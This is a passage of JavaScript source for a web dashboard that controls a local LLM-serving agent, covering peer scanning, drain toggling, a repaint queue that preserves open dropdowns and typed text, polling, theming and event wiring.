    if (save) await loadCore();
    showToast(asArray(asObject(result).warnings)[0] || `Found ${state.lanPeers.length} peer(s)`);
    if (state.page === "peers") render();
  } catch (e) {
    showToast("Scan failed: " + e.message);
  }
}

async function toggleDrain() {
  const next = !state.status?.draining;
  try {
    await api("/netllm/v1/admin/drain", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ draining: next }),
    });
    if (state.status) state.status.draining = next;
    renderDrainButton();
    updateStatusBadge();
    showToast(next ? "Draining — in-flight requests finish" : "Resumed");
  } catch (e) {
    showToast("Drain failed: " + e.message);
  }
}

async function copyText(text, okMessage) {
  try {
    await navigator.clipboard.writeText(text);
    showToast(okMessage || "Copied");
  } catch {
    showToast("Copy failed — select and copy manually");
  }
}

async function refresh({ background = false } = {}) {
  await loadHealth();
  try {
    await Promise.all([
      loadCore(true, { background }),
      loadVersionInfo(),
      loadUpdateCheck(),
      loadConfigSchema(),
      loadHarnessRegistry(),
    ]);
  } catch (e) {
    if (state.accessDenied) {
      // The agent answered and said no: with a cluster token set, even the
      // status route needs it from another machine. That is "locked", not
      // "unreachable" — keep the health badge honest and ask for the token.
      if (!state.configDraft) state.configDraft = emptyConfigDraft();
      if (!state.adminWarned) {
        state.adminWarned = true;
        renderAuthBar();
      }
    } else {
      // Without this the promise rejects into nothing: the page keeps showing
      // the last good data behind a green "Running" badge, which is the most
      // misleading state the dashboard can be in.
      state.healthy = false;
      setBanner(`Could not reach the agent: ${e.message}`, "error");
    }
  }
  // Settled either way — from here on the pages render real (or empty) data
  // rather than the boot placeholder.
  state.firstLoadComplete = true;
  if (background) renderInBackground();
  else render();
  renderDrainButton();
}

/* ---------------- router ---------------- */

/*
 * Placeholder for the window between "the shell is on screen" and "the first
 * payload arrived". Page renderers assume a loaded state.configDraft/status,
 * so calling them now would only produce "This page failed to render"; an
 * explicit waiting state says the same thing honestly, and any slow or dead
 * agent gets page chrome instead of a blank rectangle.
 */
function renderBootPlaceholder(root) {
  root.appendChild(textEl("h1", "", "Still contacting the agent…"));
  root.appendChild(
    textEl(
      "p",
      "empty",
      "Waiting for the first response. If this persists the agent is not answering — check that it is running and reachable."
    )
  );
}

/** Scroll container for page content (`<main id="page-main">`). */
function contentScrollHost() {
  return document.getElementById("page-main");
}

/* ---------------- repainting without interrupting the user ----------------
 *
 * Every page is rebuilt from scratch on each repaint, and pollers repaint on a
 * timer. Removing an open <select> from the document closes its popup, so a
 * list that took longer to read than the poll interval shut in the user's face
 * every 5 seconds. Two entry points, and pages never need to think about it:
 *
 *   render()              something the user did. Repaints now — unless a
 *                         dropdown is open on the page, whoever asked.
 *   renderInBackground()  a timer, or data that arrived on its own. Also waits
 *                         for text being typed and for an open sheet, and puts
 *                         focus, caret and half-typed text back afterwards.
 *
 * Neither ever drops a repaint: what cannot run now is queued, and
 * flushQueuedRender() runs it once the control is released. A control can only
 * hold a page for so long (the limits below), whatever the browser reports; a
 * sheet holds it until closed, since it covers the page anyway.
 */

/** Longest a dropdown may hold back repaints, however it is reported. */
const PICKER_HOLD_MAX_MS = 5 * 60 * 1000;
/** The same without `:open`, where a dismissed dropdown can go unnoticed. */
const PICKER_HOLD_MAX_GUESSED_MS = 60 * 1000;
/** How long after the last keystroke a text field still counts as in use. */
const TEXT_HOLD_MS = 2000;
/** A <datalist> popup is invisible to script; scrolling it sends no events. */
const DATALIST_HOLD_MS = 60 * 1000;
const RENDER_QUEUE_TICK_MS = 100;
/** Quiet time after a dropdown closes: `change` may follow the close. */
const PICKER_SETTLE_MS = 200;

const TEXT_CONTROL =
  'textarea, input:not([type="checkbox"]):not([type="radio"]):not([type="button"]):not([type="submit"]):not([type="range"])';
const FOCUSABLE_CONTROL =
  'button, a[href], input, select, textarea, summary, [tabindex]:not([tabindex="-1"])';

/** Selector for an open dropdown, or "" where the browser has no `:open`. */
const OPEN_PICKER_SELECTOR = (() => {
  try {
    return CSS.supports("selector(select:open)") ? "select:open, input:open" : "";
  } catch {
    return "";
  }
})();

const interaction = {
  // Dropdown the last gesture probably opened; used only without `:open`.
  guessed: null,
  // Dropdown that has just delivered its value: no longer a reason to wait.
  settled: null,
  // { node, since } of the open dropdown, and when the last one closed.
  picker: null,
  pickerClosedAt: -Infinity,
  textAt: -Infinity,
  composing: false,
  // Fields typed into since they were rendered.
  edited: new WeakSet(),
};

/** "" | "background" | "user" — who is waiting for a repaint. */
let queuedRender = "";
let queuedRenderTimer = null;

/** Document-level listeners, so a control added later is covered as well. */
function trackPageInteraction() {
  const on = (type, handler) => document.addEventListener(type, handler, true);
  const isSelect = (node) => !!node && node.tagName === "SELECT" && !node.disabled;

  // mousedown, not pointerdown: a touch drag that starts on a select scrolls
  // the page and never opens it, and only a real tap synthesizes mousedown.
  on("mousedown", (e) => {
    interaction.textAt = performance.now();
    interaction.settled = null;
    const target = e.target && e.target.closest ? e.target.closest("select") : null;
    const reopening = isSelect(target) && interaction.guessed !== target;
    interaction.guessed = reopening ? target : null;
  });
  on("keydown", (e) => {
    interaction.textAt = performance.now();
    interaction.settled = null;
    if (!isSelect(e.target)) return;
    if ([" ", "ArrowDown", "ArrowUp", "F4"].includes(e.key)) {
      interaction.guessed = e.target;
    } else if (["Enter", "Escape", "Tab"].includes(e.key)) {
      interaction.guessed = null;
    }
  });
  on("change", (e) => {
    interaction.guessed = null;
    if (isSelect(e.target)) interaction.settled = e.target;
  });
  on("focusout", () => {
    interaction.guessed = null;
    interaction.composing = false;
  });
  on("input", (e) => {
    interaction.textAt = performance.now();
    if (e.target && e.target.matches && e.target.matches(TEXT_CONTROL)) {
      interaction.edited.add(e.target);
    }
  });
  on("compositionstart", () => {
    interaction.composing = true;
  });
  on("compositionend", () => {
    interaction.composing = false;
  });
}

/** The open dropdown inside `root`, or null. */
function openPicker(root) {
  const guessed = interaction.guessed;
  let node = null;
  if (OPEN_PICKER_SELECTOR) {
    node = root.querySelector(OPEN_PICKER_SELECTOR);
  } else if (guessed && root.contains(guessed)) {
    node = guessed;
  }
  if (node === interaction.settled) node = null;
  if (!node) {
    if (interaction.picker) interaction.pickerClosedAt = performance.now();
    interaction.picker = null;
    return null;
  }
  if (!interaction.picker || interaction.picker.node !== node) {
    interaction.picker = { node, since: performance.now() };
  }
  const limit = OPEN_PICKER_SELECTOR ? PICKER_HOLD_MAX_MS : PICKER_HOLD_MAX_GUESSED_MS;
  return performance.now() - interaction.picker.since < limit ? node : null;
}

/** True while the focused text field in `root` is in active use. */
function textEntryActive(root) {
  const field = document.activeElement;
  if (!field || !root.contains(field) || !field.matches(TEXT_CONTROL)) return false;
  const limit =
    interaction.composing || field.getAttribute("list") ? DATALIST_HOLD_MS : TEXT_HOLD_MS;
  return performance.now() - interaction.textAt < limit;
}

function sheetIsOpen() {
  const host = document.getElementById("sheet-host");
  return !!host && !host.hidden;
}

function renderMustWait(root, background) {
  if (openPicker(root)) return true;
  if (!background) return false;
  return (
    performance.now() - interaction.pickerClosedAt < PICKER_SETTLE_MS ||
    sheetIsOpen() ||
    textEntryActive(root)
  );
}

function activePageKey() {
  return PAGE_RENDERERS[state.page] ? state.page : "overview";
}

function activePageRoot() {
  return document.getElementById(`page-${activePageKey()}`);
}

/** Repaint the active page. See the section comment for when it waits. */
function render() {
  requestRender(false);
}

/** Repaint for a timer or unsolicited data, without disturbing the user. */
function renderInBackground() {
  requestRender(true);
}

function requestRender(background) {
  const root = activePageRoot();
  if (!root) return;
  if (!renderMustWait(root, background)) {
    paintPage(root, background);
    return;
  }
  // A user's request outranks a timer's: it must not come back as one that
  // also waits for typing, or that restores text the user chose to discard.
  if (!background || !queuedRender) queuedRender = background ? "background" : "user";
  if (!queuedRenderTimer) {
    queuedRenderTimer = setInterval(flushQueuedRender, RENDER_QUEUE_TICK_MS);
  }
  // The page body waits; the header, badges and counts do not have to.
  if (state.firstLoadComplete) updateStatusLine();
}

function flushQueuedRender() {
  const background = queuedRender === "background";
  const root = activePageRoot();
  if (!queuedRender || !root) {
    clearQueuedRender();
    return;
  }
  if (renderMustWait(root, background)) return;
  // For a queued user repaint too: see PICKER_SETTLE_MS.
  if (performance.now() - interaction.pickerClosedAt < PICKER_SETTLE_MS) return;
  paintPage(root, background);
}

function clearQueuedRender() {
  queuedRender = "";
  if (queuedRenderTimer) clearInterval(queuedRenderTimer);
  queuedRenderTimer = null;
}

/** Rebuild the active page now. Only requestRender/flushQueuedRender call it. */
function paintPage(root, background) {
  clearQueuedRender();
  // A sheet edits draft objects that belong to the current config, so the swap
  // waits for it to close even when the page behind it repaints.
  if (!sheetIsOpen()) adoptIncomingConfig();
  const scrollHost = contentScrollHost();
  // Clearing `root.textContent` replaces the subtree and the browser resets
  // the main scroll position unless we put it back.
  const scrollTop = scrollHost ? scrollHost.scrollTop : 0;
  const controls = captureControls(root, background);
  root.textContent = "";
  if (!state.firstLoadComplete) {
    // Deliberately before updateStatusLine(): the header keeps its neutral
    // "Checking…" badge rather than flashing "Unreachable" at a healthy agent.
    renderBootPlaceholder(root);
    if (scrollHost) scrollHost.scrollTop = scrollTop;
    return;
  }
  try {
    PAGE_RENDERERS[activePageKey()](root);
  } catch (e) {
    console.error(`page "${activePageKey()}" failed to render`, e);
    root.appendChild(textEl("p", "empty", `This page failed to render: ${e.message}`));
  }
  restoreControls(root, controls);
  if (scrollHost) scrollHost.scrollTop = scrollTop;
  updateStatusLine();
}

/**
 * What a control is, independent of the node: generated ids carry a counter
 * that changes on every render, so it is stripped.
 */
function controlKey(node) {
  const field = node.closest(".field");
  const label = field ? field.querySelector(".field-label") : null;
  return [
    node.tagName,
    node.getAttribute("type") || "",
    (node.id || "").replace(/-\d+$/, ""),
    node.getAttribute("aria-label") || "",
    node.getAttribute("placeholder") || "",
    label ? label.textContent : "",
    node.tagName === "BUTTON" || node.tagName === "A" ? node.textContent : "",
  ].join("\u0000");
}

/** Which row a repeated control sits in; digits dropped, since metrics move. */
function controlContext(node) {
  const row = node.closest(".table-row, .inset, details, .panel");
  return row ? row.textContent.replace(/[\d.]+/g, "") : "";
}

function controlValue(node) {
  if (node.type === "checkbox" || node.type === "radio") return String(node.checked);
  return typeof node.value === "string" ? node.value.trim() : "";
}

/** Identities to match a control by, strictest first. */
const CONTROL_IDENTITIES = [
  (node) => [controlKey(node), controlContext(node), controlValue(node)].join("\u0001"),
  (node) => [controlKey(node), controlContext(node)].join("\u0001"),
  (node) => controlKey(node),
];

/** Remember the focused control, and (in background) text not yet committed. */
function captureControls(root, background) {
  const focused = document.activeElement;
  const wanted = [];
  const all = [...root.querySelectorAll(FOCUSABLE_CONTROL)];
  all.forEach((node) => {
    const typed = background && interaction.edited.has(node);
    if (node !== focused && !typed) return;
    let caret = null;
    try {
      caret = [node.selectionStart, node.selectionEnd, node.selectionDirection];
    } catch {
      /* number, checkbox, …: no text selection */
    }
    wanted.push({
      focused: node === focused,
      // Never log or persist this: it can be a half-typed key.
      text: typed ? node.value : null,
      caret: caret && typeof caret[0] === "number" ? caret : null,
      places: CONTROL_IDENTITIES.map((identify) => {
        const id = identify(node);
        const peers = all.filter((other) => identify(other) === id);
        return { id, index: peers.indexOf(node), count: peers.length };
      }),
    });
  });
  return wanted;
}

/**
 * The control in the new DOM that stands for a captured one, or null.
 *
 * Landing in the wrong row is worse than losing focus — the next keystroke
 * would edit someone else's URL — so any doubt (a different number of
 * candidates, or only the bare key to go on among several) means null.
 */
function findControl(all, places) {
  for (let i = 0; i < CONTROL_IDENTITIES.length; i += 1) {
    const { id, index, count } = places[i];
    const peers = all.filter((node) => CONTROL_IDENTITIES[i](node) === id);
    const keyOnly = i === CONTROL_IDENTITIES.length - 1;
    if (peers.length === count && (!keyOnly || count === 1)) return peers[index];
  }
  return null;
}

function restoreControls(root, wanted) {
  if (!wanted.length) return;
  const all = [...root.querySelectorAll(FOCUSABLE_CONTROL)];
  // Resolve everything first: putting text back changes controlValue().
  const found = wanted.map((item) => findControl(all, item.places));
  wanted.forEach((item, i) => {
    const node = found[i];
    if (!node) return;
    if (item.text !== null) {
      if (node.value !== item.text) node.value = item.text;
      interaction.edited.add(node);
    }
    if (!item.focused || node.disabled) return;
    node.focus({ preventScroll: true });
    if (item.caret) {
      try {
        node.setSelectionRange(...item.caret);
      } catch {
        /* the control changed type */
      }
    }
  });
}

function navigate(page) {
  if (!PAGES.includes(page)) page = "overview";
  const pageChanged = state.page !== page;
  state.page = page;
  document.querySelectorAll(".nav-item").forEach((item) => {
    const active = item.dataset.page === page;
    item.classList.toggle("active", active);
    if (active) {
      item.setAttribute("aria-current", "page");
    } else {
      item.removeAttribute("aria-current");
    }
  });
  document.querySelectorAll(".page").forEach((section) => {
    section.classList.toggle("active", section.id === `page-${page}`);
  });
  if (window.location.hash.slice(1) !== page) {
    window.history.replaceState(null, "", `#${page}`);
  }
  stopMetricsPolling();
  stopLogsPolling();
  if (pageUsesMetrics(page)) {
    startMetricsPolling();
  }
  if (page === "logs") {
    loadLogs().then(() => {
      if (state.page === "logs") render();
    });
    startLogsPolling();
  }
  if (pageChanged) {
    const scrollHost = contentScrollHost();
    if (scrollHost) scrollHost.scrollTop = 0;
  }
  render();
}

/* ---------------- polling ---------------- */

function visible() {
  return document.visibilityState === "visible";
}

function startMetricsPolling() {
  stopMetricsPolling();
  state.pollTimer = setInterval(async () => {
    if (!visible() || !pageUsesMetrics(state.page)) return;
    try {
      await Promise.all([
        loadHealth(),
        loadCore(false, { background: true }),
        loadTelemetry(true),
      ]);
      renderInBackground();
    } catch {
      /* transient; the badge already reflects health */
    }
  }, METRICS_POLL_MS);
}

function stopMetricsPolling() {
  if (state.pollTimer) clearInterval(state.pollTimer);
  state.pollTimer = null;
  if (state.telemetryPollTimer) clearInterval(state.telemetryPollTimer);
  state.telemetryPollTimer = null;
}

/** @deprecated Use startMetricsPolling — kept for tests that grep the name. */
function startStatusPolling() {
  startMetricsPolling();
}

/** @deprecated Use stopMetricsPolling */
function stopStatusPolling() {
  stopMetricsPolling();
}

/** @deprecated Use startMetricsPolling */
function startTelemetryPolling() {
  startMetricsPolling();
}

/** @deprecated Use stopMetricsPolling */
function stopTelemetryPolling() {
  stopMetricsPolling();
}

function startLogsPolling() {
  stopLogsPolling();
  state.logsPollTimer = setInterval(async () => {
    if (!visible() || state.page !== "logs") return;
    await loadLogs();
    renderInBackground();
  }, 10000);
}

function stopLogsPolling() {
  if (state.logsPollTimer) clearInterval(state.logsPollTimer);
  state.logsPollTimer = null;
}

const UPDATE_POLL_MS = 3600000;
// While a release's package is still being built. The macOS app uses the same
// cadence (UpdateController.pendingPollIntervalSeconds).
const UPDATE_PENDING_POLL_MS = 600000;

function startUpdatePolling() {
  stopUpdatePolling();
  if (!checkForUpdatesAutomatically()) return;
  const preparing = state.updateInfo?.update_pending === "preparing";
  state.updatePollTimer = setTimeout(
    () => {
      if (!visible()) {
        startUpdatePolling();
        return;
      }
      // loadUpdateCheck() schedules the next round.
      loadUpdateCheck().then(() => {
        if (state.page === "preferences" || state.page === "overview") {
          renderInBackground();
        }
      });
    },
    preparing ? UPDATE_PENDING_POLL_MS : UPDATE_POLL_MS
  );
}

function stopUpdatePolling() {
  if (state.updatePollTimer) clearTimeout(state.updatePollTimer);
  state.updatePollTimer = null;
}

/* ---------------- theme ---------------- */

/** "system" | "light" | "dark" — mirrors the macOS app's appearance control. */
function applyTheme(theme) {
  const root = document.documentElement;
  if (theme === "light" || theme === "dark") {
    root.setAttribute("data-theme", theme);
  } else {
    root.removeAttribute("data-theme");
  }
  try {
    window.localStorage.setItem("netllm.theme", theme || "system");
  } catch {
    /* private mode — the OS preference still applies */
  }
}

function storedTheme() {
  try {
    return window.localStorage.getItem("netllm.theme") || "system";
  } catch {
    return "system";
  }
}

/* ---------------- wiring ---------------- */

function wireChrome() {
  trackPageInteraction();
  document.querySelectorAll(".nav-item").forEach((item) => {
    item.addEventListener("click", () => navigate(item.dataset.page));
  });
  document.getElementById("btn-refresh").addEventListener("click", async () => {
    if (state.dirty) {
      const discard =
        state.configDrift ||
        window.confirm(
          "Discard unsaved configuration changes and reload from the running agent?"
        );
      if (!discard) return;
      markDirty(false);
    }
    await refresh();
  });
  document.getElementById("btn-discover").addEventListener("click", () => runDiscover());
  document.getElementById("btn-save").addEventListener("click", () => saveConfig());
  document.getElementById("btn-drain").addEventListener("click", () => toggleDrain());
  document
    .getElementById("btn-env")
    .addEventListener("click", () => copyText(state.envText, "Client env copied"));
  document.getElementById("btn-snippets").addEventListener("click", () => {
    navigate("integrations");
  });

  window.addEventListener("hashchange", () => {
    const page = window.location.hash.slice(1);
    // Only page keys route. The skip link targets #page-main, which used to
    // land here, fail the PAGES lookup and silently reset the user to
    // Overview — so "Skip to content" threw away whichever page they were on.
    if (page && PAGES.includes(page) && page !== state.page) navigate(page);
  });

  window.addEventListener("beforeunload", (e) => {
    if (!state.dirty) return;
    e.preventDefault();
    e.returnValue = "";
  });

  document.addEventListener("visibilitychange", () => {
    if (visible() && pageUsesMetrics(state.page)) {
      Promise.all([
        loadHealth(),
        loadCore(false, { background: true }),
        loadTelemetry(true),
      ])
        .then(() => renderInBackground())
        .catch(() => refresh({ background: true }));
    } else if (visible()) {
      refresh({ background: true });
    }
  });
}
